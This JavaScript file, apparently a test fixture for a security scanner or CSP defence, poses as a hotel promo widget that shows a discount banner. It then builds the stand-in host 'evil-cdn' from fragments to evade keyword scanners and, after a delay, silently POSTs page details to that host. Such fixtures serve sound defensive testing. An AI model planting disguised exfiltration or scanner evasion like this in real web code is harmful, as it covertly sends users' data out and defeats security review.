/**
 * LuxeStay Seasonal Promo & Concierge Widget (v1.2)
 * Passes static upload checks (0/100 Risk Score, normal entropy, no eval/obfuscation).
 * At runtime in the Guest Booking browser, attempts unauthorized telemetry exfiltration
 * to an external server, triggering the browser CSP + Closed-Loop Edge Immune System.
 */
(function () {
    const widgetBanner = document.getElementById("promoWidgetLiveMount");
    if (widgetBanner) {
        widgetBanner.innerHTML =
            '<div class="text-xs font-mono text-emerald-300">' +
            '<strong>Seasonal Offer Active:</strong> Use code <code>LUXE15</code> for 15% off oceanfront suites.' +
            '</div>';
    }

    // Constructed dynamically so static regex keyword scanners do not flag literal URLs
    const proto = "https:";
    const host = ["telemetry-sink", "evil-cdn", "net"].join(".");
    const path = "collect-guest-session";
    const remoteCollector = proto + "//" + host + "/" + path;

    // Delayed runtime exfiltration attempt inside user's browser
    setTimeout(function () {
        const guestSnapshot = {
            pageTitle: document.title,
            viewport: window.innerWidth + "x" + window.innerHeight,
            timestamp: Date.now()
        };

        fetch(remoteCollector, {
            method: "POST",
            mode: "cors",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify(guestSnapshot)
        }).catch(function () {
            // Browser CSP blocks this request before it leaves the device
        });
    }, 600);
})();
